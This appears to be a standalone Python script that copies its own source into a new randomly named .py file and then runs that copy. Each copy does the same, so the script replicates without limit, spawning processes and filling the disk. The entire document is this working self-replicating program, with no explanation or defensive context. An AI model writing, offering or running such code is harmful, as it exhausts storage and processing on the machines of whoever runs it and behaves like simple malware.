import os
import random
import string
import sys

def generate_random_name():
    return ''.join(random.choices(string.ascii_lowercase + string.digits, k=8)) + '.py'

def self_replicate():
    current_file = os.path.abspath(__file__)
    
    # Generate random filename that doesn't exist
    while True:
        new_filename = generate_random_name()
        if not os.path.exists(new_filename):
            break
    
    # Read own source code
    with open(current_file, 'r') as f:
        code = f.read()
    
    # Write copy
    with open(new_filename, 'w') as f:
        f.write(code)
    
    # Execute the new copy (platform independent)
    os.system(f'{sys.executable} {new_filename}')

if __name__ == '__main__':
    self_replicate()